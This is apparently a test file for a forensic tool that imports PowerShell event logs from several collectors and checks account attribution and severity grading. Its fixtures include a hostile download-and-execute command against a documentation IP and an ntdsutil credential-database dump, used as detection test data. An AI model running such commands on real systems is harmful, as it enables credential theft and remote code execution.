import { describe, expect, it } from "vitest";
import { canonicalConformanceIssues } from "../../src/analysis/canonicalEvent.js";
import { parseChainsawReport } from "../../src/analysis/chainsawImport.js";
import { correlateEvents } from "../../src/analysis/correlate.js";
import { parseEvtxXml } from "../../src/analysis/evtxXmlImport.js";
import { powerShellAccount, PIPELINE_EID } from "../../src/analysis/psAccount.js";
import { parseSiemExport, type SiemEvent } from "../../src/analysis/siemImport.js";
import type { ForensicEvent } from "../../src/analysis/stateTypes.js";
import { parseVelociraptorJson } from "../../src/analysis/velociraptorImport.js";

// #4212: a PowerShell record says who ran the script in its System block (a SID), or in the user
// fields the shipper wrote. The importers dropped both, so the same script run by two accounts was one
// counted row with no account.

const PS_OP = "Microsoft-Windows-PowerShell/Operational";
const HOST = "SRV-DEMO.example.com";
// Two accounts of one domain: only the last number differs.
const ADMIN = "S-1-5-21-1000000001-1000000002-1000000003-1104";
const INTRUDER = "S-1-5-21-1000000001-1000000002-1000000003-1105";
const SCRIPT = "nltest /dclist:lab.example.com; Get-ADUser -Filter *; IEX $loader";

const context = (...users: string[]): string =>
  [
    "        Severity = Informational",
    "        Host Name = ConsoleHost",
    "        Command Name = Get-ADUser",
    ...users.map((u) => `        User = ${u}`),
    "        Connected User = ",
    "        Shell ID = Microsoft.PowerShell",
  ].join("\r\n");

/** The block the engine writes as the second element of event 800, in the older log. */
const engineContext = (user: string): string =>
  [
    "\tDetailSequence=1",
    "\tDetailTotal=1",
    "",
    `\tUserId=${user}`,
    "\tHostName=ConsoleHost",
    "\tHostApplication=powershell.exe",
    "\tScriptName=",
    "\tCommandLine=Get-Date",
  ].join("\r\n");

describe("powerShellAccount", () => {
  it.each([
    ["the key the EVTX readers write", { SecurityUserID: ADMIN }],
    ["Winlogbeat", { winlog: { user: { identifier: ADMIN } } }],
    ["Winlogbeat 6", { user: { identifier: ADMIN } }],
    ["ECS", { user: { id: ADMIN } }],
    ["NXLog", { UserID: ADMIN }],
    ["a DetectRaptor row", { UserSID: ADMIN }],
    ["a flat Chainsaw row", { SystemData: { Security_attributes: { UserID: ADMIN } } }],
    ["a System block", { System: { Security: { UserID: ADMIN } } }],
    [
      "the evtx crate's System block",
      { Event: { System: { Security: { "#attributes": { UserID: ADMIN } } } } },
    ],
  ])("reads the SID of %s, and never as a name", (_label, rec) => {
    const who = powerShellAccount(rec, {});
    expect(who.account).toEqual({ id: ADMIN });
    expect(who.actor).toBeUndefined();
  });

  it("reads a recorded name as the actor and the account, with the SID beside it", () => {
    const user = { identifier: ADMIN, domain: "CORP", name: "demo-a" };
    const who = powerShellAccount({ winlog: { user } }, {});
    expect(who.actor).toEqual({ kind: "account", name: "CORP\\demo-a", domain: "CORP" });
    expect(who.account).toEqual({ id: ADMIN, name: "CORP\\demo-a", domain: "CORP" });
  });

  it("reads the user of a pipeline record's context when the record holds no SID", () => {
    const who = powerShellAccount({}, { ContextInfo: context("CORP\\demo-a") });
    expect(who.account).toEqual({ name: "CORP\\demo-a", domain: "CORP" });
    expect(powerShellAccount({ UserSID: ADMIN }, { ContextInfo: context("CORP\\demo-b") }).account).toEqual({
      id: ADMIN,
    });
  });

  it.each([
    [
      "two User lines, of which one can be forged",
      {},
      { ContextInfo: context("CORP\\demo-a", "CORP\\demo-b") },
    ],
    ["an empty User line", {}, { ContextInfo: context("") }],
    ["no user at all", { user: { name: "-" } }, {}],
    ["the nobody SID", { SecurityUserID: "S-1-0-0" }, {}],
    ["text that is no SID", { SecurityUserID: "S-1-5-21-x" }, {}],
  ])("records nothing for %s", (_label, rec, data) => {
    expect(powerShellAccount(rec, data)).toEqual({});
  });

  it("reads the user of event 800 from the engine's own element only (#4234)", () => {
    const own = engineContext("CORP\\demo-a");
    const read = (data: object, eid = PIPELINE_EID, rec = {}) =>
      powerShellAccount(rec, { ...data }, eid).account;
    const who = { name: "CORP\\demo-a", domain: "CORP" };
    expect(read({ Data: ["Get-Date", own, "details"] })).toEqual(who);
    expect(read({ Data: { "#text": ["Get-Date", own, "details"] } })).toEqual(who);
    expect(read({ Data1: "Get-Date", Data2: own, Data3: "details" })).toEqual(who);
    expect(read({ param1: "Get-Date", param2: own, param3: "details" })).toEqual(who);

    expect(read({ Data: ["Get-Date", own, "details"] }, 400)).toBeUndefined();
    expect(read({ Data: ["Get-Date", own, "details"] }, PIPELINE_EID, { UserSID: ADMIN })).toEqual({
      id: ADMIN,
    });
    const forged = "\tUserId=CORP\\demo-b";
    expect(read({ Data: [forged, own, forged] })).toEqual(who);
    for (const second of [
      `${own}\r\n${forged}`, // two users, of which one can be forged
      own.replace("CommandLine=Get-Date", "CommandLine=if ($x) {\r\n  Get-Date }"), // a command of two lines
      engineContext(""),
      "",
    ])
      expect(read({ Data: [forged, second, forged] })).toBeUndefined();
    expect(read({ Data: own })).toBeUndefined();
    expect(read({ Data: [own] })).toBeUndefined();
  });

  it("does not write a SID that stands in a name field as a name", () => {
    expect(powerShellAccount({ user: { name: ADMIN } }, {})).toEqual({});
  });
});

// ── through each parser ─────────────────────────────────────────────────────────────────────────

interface Run {
  sid?: string;
  minute: number;
}
type Parsed = { events: SiemEvent[]; iocs: { type: string; value: string }[] };
const at = (minute: number): string => new Date(Date.UTC(2026, 0, 10, 8, minute)).toISOString();

const evtxXml = (runs: Run[]): Parsed =>
  parseEvtxXml(
    `<Events>${runs
      .map(
        ({ sid, minute }) => `<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event">
<System><Provider Name="Microsoft-Windows-PowerShell"/><EventID>4104</EventID>
<TimeCreated SystemTime="${at(minute)}"/><EventRecordID>${900 + minute}</EventRecordID>
<Execution ProcessID="5150" ThreadID="12"/><Channel>${PS_OP}</Channel><Computer>${HOST}</Computer>
<Security${sid ? ` UserID="${sid}"` : ""}/></System>
<EventData><Data Name="MessageNumber">1</Data><Data Name="MessageTotal">1</Data>
<Data Name="ScriptBlockText">${SCRIPT}</Data></EventData></Event>`,
      )
      .join("")}</Events>`,
  );

const chainsawNested = (runs: Run[]): Parsed =>
  parseChainsawReport(
    JSON.stringify(
      runs.map(({ sid, minute }) => ({
        group: "Sigma",
        kind: "individual",
        document: {
          kind: "evtx",
          data: {
            Event: {
              System: {
                Provider: { "#attributes": { Name: "Microsoft-Windows-PowerShell" } },
                EventID: 4104,
                Channel: PS_OP,
                Computer: HOST,
                Security: sid ? { "#attributes": { UserID: sid } } : null,
                TimeCreated: { "#attributes": { SystemTime: at(minute) } },
              },
              EventData: { ScriptBlockText: SCRIPT },
            },
          },
        },
        rule: { name: "Demo discovery rule", level: "medium", tags: [] },
        timestamp: at(minute),
      })),
    ),
  );

const chainsawFlat = (runs: Run[]): Parsed =>
  parseChainsawReport(
    JSON.stringify(
      runs.map(({ sid, minute }) => ({
        EventTime: at(minute),
        Detection: "Demo discovery rule",
        Severity: "medium",
        "Rule Group": "Sigma",
        Computer: HOST,
        Channel: PS_OP,
        EventID: 4104,
        SystemData: {
          EventID: 4104,
          Channel: PS_OP,
          Computer: HOST,
          ...(sid ? { Security_attributes: { UserID: sid } } : {}),
          TimeCreated_attributes: { SystemTime: at(minute) },
        },
        EventData: { ScriptBlockText: SCRIPT },
      })),
    ),
  );

const veloNested = (runs: Run[]): Parsed =>
  parseVelociraptorJson(
    JSON.stringify(
      runs.map(({ sid, minute }) => ({
        System: {
          EventID: { Value: 4104 },
          Channel: PS_OP,
          Computer: HOST,
          ...(sid ? { Security: { UserID: sid } } : {}),
          TimeCreated: { SystemTime: Date.parse(at(minute)) / 1000 },
        },
        EventData: { ScriptBlockText: SCRIPT },
      })),
    ),
  );

const veloFlat = (runs: Run[]): Parsed =>
  parseVelociraptorJson(
    JSON.stringify(
      runs.map(({ sid, minute }) => ({
        EventTime: at(minute),
        Detection: "Demo discovery rule",
        Computer: HOST,
        Channel: PS_OP,
        EventID: 4104,
        ...(sid ? { UserSID: sid } : {}),
        EventData: { ScriptBlockText: SCRIPT },
      })),
    ),
    { artifact: "DetectRaptor.Windows.Detection.Evtx" },
  );

// The same collection exported from Elasticsearch: every column is one dotted key.
const veloDotted = (runs: Run[]): Parsed =>
  parseVelociraptorJson(
    JSON.stringify(
      runs.map(({ sid, minute }) => ({
        _index: "artifact_detectraptor_windows_detection_evtx",
        "@timestamp": at(minute),
        "Detection.Name": "Demo discovery rule",
        Computer: HOST,
        "System.EventID.Value": 4104,
        "System.Channel": PS_OP,
        ...(sid ? { "System.Security.UserID": sid } : {}),
        "EventData.ScriptBlockText": SCRIPT,
        "Artifact.keyword": "DetectRaptor.Windows.Detection.Evtx",
      })),
    ),
  );

const winlogbeat = (runs: Run[]): Parsed =>
  parseSiemExport(
    JSON.stringify(
      runs.map(({ sid, minute }) => ({
        "@timestamp": at(minute),
        winlog: {
          channel: PS_OP,
          event_id: 4104,
          computer_name: HOST,
          ...(sid ? { user: { identifier: sid } } : {}),
          event_data: { ScriptBlockText: SCRIPT },
        },
      })),
    ),
  );

const nxlog = (runs: Run[]): Parsed =>
  parseSiemExport(
    JSON.stringify(
      runs.map(({ sid, minute }) => ({
        EventID: 4104,
        Channel: PS_OP,
        Hostname: HOST,
        "@timestamp": at(minute),
        ScriptBlockText: SCRIPT,
        ...(sid ? { UserID: sid } : {}),
      })),
    ),
  );

/** A row as the case holds it. */
const stored = (e: SiemEvent, i: number): ForensicEvent => ({
  ...e,
  id: `e${i}`,
  relatedFindingIds: [],
  sourceScreenshots: [],
});
const scriptRows = (r: Parsed): SiemEvent[] => r.events.filter((e) => /EID 4104/.test(e.description));

describe.each([
  ["Windows event XML", evtxXml],
  ["Chainsaw, embedded event", chainsawNested],
  ["Chainsaw, flat row", chainsawFlat],
  ["Velociraptor, parsed event", veloNested],
  ["Velociraptor, DetectRaptor row", veloFlat],
  ["Velociraptor, exported from Elasticsearch", veloDotted],
  ["Winlogbeat", winlogbeat],
  ["NXLog", nxlog],
])("the same script by two accounts: %s", (_label, parse) => {
  it("gives one row per account", () => {
    const rows = scriptRows(
      parse([
        { sid: ADMIN, minute: 0 },
        { sid: INTRUDER, minute: 1 },
      ]),
    );
    expect(rows.map((e) => e.canonical?.account?.id)).toEqual([ADMIN, INTRUDER]);
    expect(rows.every((e) => e.canonical?.actor === undefined)).toBe(true);
    for (const e of rows) expect(canonicalConformanceIssues(e.canonical)).toEqual([]);
    expect(correlateEvents(rows.map(stored))).toHaveLength(2);
  });

  it("counts a repeat by one account on one row, and changes nothing but the account", () => {
    const [mine, ...others] = scriptRows(
      parse([
        { sid: ADMIN, minute: 0 },
        { sid: ADMIN, minute: 1 },
      ]),
    );
    expect(others).toEqual([]);
    expect(mine.count).toBe(2);
    const [plain] = scriptRows(parse([{ minute: 0 }, { minute: 1 }]));
    expect(plain.canonical?.account).toBeUndefined();
    expect([mine.description, mine.severity, mine.mitreTechniques]).toEqual([
      plain.description,
      plain.severity,
      plain.mitreTechniques,
    ]);
  });
});

describe("pipeline records (event 4103)", () => {
  const pipeline = (user: string, minute: number, channel = PS_OP) => ({
    "@timestamp": at(minute),
    log_name: channel,
    computer_name: HOST,
    event_id: 4103,
    event_data: {
      ContextInfo: context(user),
      Payload: 'CommandInvocation(Get-ADUser): "Get-ADUser"',
    },
  });

  it("gives one row per user named in the record's context", () => {
    const r = parseSiemExport(
      JSON.stringify([pipeline("CORP\\demo-a", 0), pipeline("CORP\\demo-b", 1), pipeline("CORP\\demo-a", 2)]),
    );
    expect(r.events.map((e) => [e.canonical?.actor?.name, e.count ?? 1])).toEqual([
      ["CORP\\demo-a", 2],
      ["CORP\\demo-b", 1],
    ]);
  });

  it("reads no account on a channel that is not PowerShell's", () => {
    const rec = { ...pipeline("CORP\\demo-a", 0, "Application"), user: { identifier: ADMIN } };
    const r = parseSiemExport(JSON.stringify([rec]));
    expect(r.events[0].canonical?.account).toBeUndefined();
    expect(r.events[0].canonical?.actor).toBeUndefined();
  });
});

// #4234: the older "Windows PowerShell" log has no SID on its records.
describe("pipeline records of the older log (event 800)", () => {
  const OLD = "Windows PowerShell";
  interface Ran {
    user: string;
    minute: number;
    command?: string;
    details?: string;
  }
  const DETAILS = `CommandInvocation(Get-Date): "Get-Date"\r\n\tUserId=CORP\\forged`;
  const parts = ({ user, command = "Get-Date", details = DETAILS }: Ran): string[] => [
    command,
    engineContext(user),
    details,
  ];
  // The message Windows renders from the same three elements; a Velociraptor row carries it.
  const message = (r: Ran): string => {
    const [command, context, details] = parts(r);
    return `Pipeline execution details for command line: ${command}. \r\n\r\nContext Information: \r\n${context} \r\n\r\nDetails: \r\n${details}`;
  };
  const text = (s: string): string => s.replace(/&/g, "&amp;").replace(/</g, "&lt;").replace(/"/g, "&quot;");

  const xml = (runs: Ran[]): Parsed =>
    parseEvtxXml(
      `<Events>${runs
        .map(
          (r) => `<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event">
<System><Provider Name="PowerShell"/><EventID Qualifiers="0">800</EventID>
<TimeCreated SystemTime="${at(r.minute)}"/><EventRecordID>${700 + r.minute}</EventRecordID>
<Channel>${OLD}</Channel><Computer>${HOST}</Computer><Security/></System>
<EventData>${parts(r)
            .map((p) => `<Data>${text(p)}</Data>`)
            .join("")}</EventData></Event>`,
        )
        .join("")}</Events>`,
    );
  // The evtx crate writes unnamed elements as one "#text" list.
  const chainsaw = (runs: Ran[]): Parsed =>
    parseChainsawReport(
      JSON.stringify(
        runs.map((r) => ({
          group: "Sigma",
          kind: "individual",
          document: {
            kind: "evtx",
            data: {
              Event: {
                System: {
                  Provider_attributes: { Name: "PowerShell" },
                  EventID: 800,
                  Channel: OLD,
                  Computer: HOST,
                  Security: null,
                  TimeCreated_attributes: { SystemTime: at(r.minute) },
                },
                EventData: { Data: { "#text": parts(r) } },
              },
            },
          },
          name: "Demo discovery rule",
          level: "medium",
          tags: [],
          timestamp: at(r.minute),
        })),
      ),
    );
  const winlogbeat800 = (runs: Ran[]): Parsed =>
    parseSiemExport(
      JSON.stringify(
        runs.map((r) => {
          const [param1, param2, param3] = parts(r);
          return {
            "@timestamp": at(r.minute),
            winlog: {
              channel: OLD,
              event_id: 800,
              computer_name: HOST,
              event_data: { param1, param2, param3 },
            },
          };
        }),
      ),
    );
  const velociraptor = (runs: Ran[]): Parsed =>
    parseVelociraptorJson(
      JSON.stringify(
        runs.map((r) => ({
          System: {
            EventID: { Value: 800 },
            Channel: OLD,
            Computer: HOST,
            TimeCreated: { SystemTime: Date.parse(at(r.minute)) / 1000 },
          },
          EventData: { Data: parts(r) },
          Message: message(r),
        })),
      ),
    );
  const detectRaptor = (runs: Ran[]): Parsed =>
    parseVelociraptorJson(
      JSON.stringify(
        runs.map((r) => ({
          EventTime: at(r.minute),
          Detection: "Demo discovery rule",
          Computer: HOST,
          Channel: OLD,
          EventID: 800,
          UserSID: null,
          EventData: { Data: parts(r) },
          Message: message(r),
        })),
      ),
      { artifact: "DetectRaptor.Windows.Detection.Evtx" },
    );

  describe.each([
    ["Windows event XML", xml],
    ["Chainsaw", chainsaw],
    ["Winlogbeat", winlogbeat800],
    ["Velociraptor", velociraptor],
    ["Velociraptor, DetectRaptor row", detectRaptor],
  ])("%s", (_label, parse) => {
    it("gives one row per account, and the rows stay apart in the case", () => {
      const rows = parse([
        { user: "CORP\\demo-a", minute: 0 },
        { user: "CORP\\demo-b", minute: 1 },
      ]).events;
      expect(rows.map((e) => e.canonical?.actor?.name)).toEqual(["CORP\\demo-a", "CORP\\demo-b"]);
      for (const e of rows) expect(canonicalConformanceIssues(e.canonical)).toEqual([]);
      expect(correlateEvents(rows.map(stored))).toHaveLength(2);
    });

    it("names no account when the command or the details alone hold a user line", () => {
      const forged = "Get-Date\r\n\tUserId=CORP\\forged";
      for (const e of parse([{ user: "", minute: 0, command: forged }]).events)
        expect(e.canonical?.account).toBeUndefined();
    });

    // #4252: the command stood in no row, and different commands were one counted row.
    it("shows each command on its own row, graded as the same command in a script block", () => {
      const user = "CORP\\demo-a";
      const { events, iocs } = parse([
        { user, minute: 0 },
        { user, minute: 1, command: DUMP, details: invoked("ntdsutil.exe") },
        { user, minute: 2 },
        { user, minute: 3, command: DOWNLOAD, details: invoked("Invoke-WebRequest") },
      ]);
      const row = (command: string) => events.filter((e) => e.description.includes(`CommandLine=${command}`));
      expect(events).toHaveLength(3);
      expect(row("Get-Date").map((e) => e.count)).toEqual([2]);
      for (const e of events) expect(e.description).toContain("Pipeline execution details (EID 800)");
      expect(correlateEvents(events.map(stored))).toHaveLength(3);

      const [dump] = row(DUMP);
      expect(dump.severity).toBe("High");
      expect(dump.mitreTechniques).toEqual(
        expect.arrayContaining(scriptBlock(DUMP).events[0].mitreTechniques),
      );
      const [download] = row(DOWNLOAD);
      expect(["Medium", "High"]).toContain(download.severity);
      expect(iocs.map((i) => i.value)).toEqual(
        expect.arrayContaining(["http://203.0.113.9/a.ps1", "203.0.113.9"]),
      );
    });

    it("keeps two long commands apart that differ only at the end", () => {
      const long = `Write-Output ${"a".repeat(450)}`;
      const user = "CORP\\demo-a";
      const run = (minute: number, end: string) => ({ user, minute, command: `${long} ${end}` });
      expect(parse([run(0, "one"), run(1, "two"), run(2, "one")]).events.map((e) => e.count ?? 1)).toEqual([
        2, 1,
      ]);
    });
  });

  const DUMP = 'ntdsutil "ac i ntds" "ifm" "create full C:\\Temp\\demo" q q';
  const DOWNLOAD = "Invoke-WebRequest http://203.0.113.9/a.ps1 -OutFile a.ps1; IEX (gc a.ps1 -Raw)";
  const invoked = (name: string): string => `CommandInvocation(${name}): "${name}"`;
  const scriptBlock = (script: string) =>
    parseSiemExport(
      JSON.stringify([
        {
          "@timestamp": at(0),
          winlog: {
            channel: PS_OP,
            event_id: 4104,
            computer_name: HOST,
            event_data: { ScriptBlockText: script },
          },
        },
      ]),
    );
  const only = ({ events }: Parsed): SiemEvent => {
    expect(events).toHaveLength(1);
    return events[0];
  };

  it.each([
    ["a credential dump", DUMP],
    ["a download", DOWNLOAD],
    ["a harmless command", "Get-Date"],
  ])("has the grade, techniques and indicators of the script block: %s", (_label, command) => {
    const details = "";
    const pipeline = winlogbeat800([{ user: "CORP\\demo-a", minute: 0, command, details }]);
    const block = scriptBlock(command);
    expect([pipeline.events[0].severity, pipeline.events[0].mitreTechniques]).toEqual([
      block.events[0].severity,
      block.events[0].mitreTechniques,
    ]);
    const values = (r: Parsed) => r.iocs.map((i) => `${i.type}:${i.value}`).sort();
    expect(values(pipeline)).toEqual(values(block));
  });

  it("grades what only the details show, as the newer log's pipeline record does", () => {
    const details = [
      invoked("Add-Type"),
      'ParameterBinding(Add-Type): name="TypeDefinition"; value="[DllImport("advapi32.dll")] static extern bool',
      'AdjustTokenPrivileges(IntPtr h, bool d, ref TokPriv1Luid n, int l, IntPtr p, IntPtr r);"',
    ].join("\r\n");
    const e = only(winlogbeat800([{ user: "", minute: 0, command: 'Add-Type -TypeDefinition @"', details }]));
    const newer = only(
      parseSiemExport(
        JSON.stringify([
          {
            "@timestamp": at(0),
            winlog: { channel: PS_OP, event_id: 4103, computer_name: HOST, event_data: { Payload: details } },
          },
        ]),
      ),
    );
    expect(newer.severity).not.toBe("Info");
    expect([e.severity, e.mitreTechniques]).toEqual([newer.severity, newer.mitreTechniques]);
  });

  it("grades the command and the details as two texts, never across the join", () => {
    const command = "Write-Output (New-Object Net.WebClient)";
    const alone = only(winlogbeat800([{ user: "", minute: 0, command, details: "" }]));
    const both = only(winlogbeat800([{ user: "", minute: 0, command, details: invoked("Write-Output") }]));
    expect([both.severity, both.mitreTechniques]).toEqual([alone.severity, alone.mitreTechniques]);
  });

  it("keeps the text of a record that has only its message", () => {
    const r = { user: "CORP\\demo-a", minute: 0 };
    const rec = {
      "@timestamp": at(0),
      message: message(r),
      winlog: { channel: OLD, event_id: 800, computer_name: HOST },
    };
    const e = only(parseSiemExport(JSON.stringify([rec])));
    expect(e.description).toBe(
      `Windows PowerShell Pipeline execution details for command line: Get-Date. (EID 800) @ ${HOST}`,
    );
  });

  it("counts a repeat by one account on one row, and changes nothing but the account", () => {
    const run = (user: string) =>
      xml([
        { user, minute: 0 },
        { user, minute: 1 },
      ]).events;
    const [mine, ...others] = run("CORP\\demo-a");
    expect(others).toEqual([]);
    expect(mine.count).toBe(2);
    const [plain] = run("");
    expect([mine.description, mine.severity, mine.mitreTechniques]).toEqual([
      plain.description,
      plain.severity,
      plain.mitreTechniques,
    ]);
  });
});
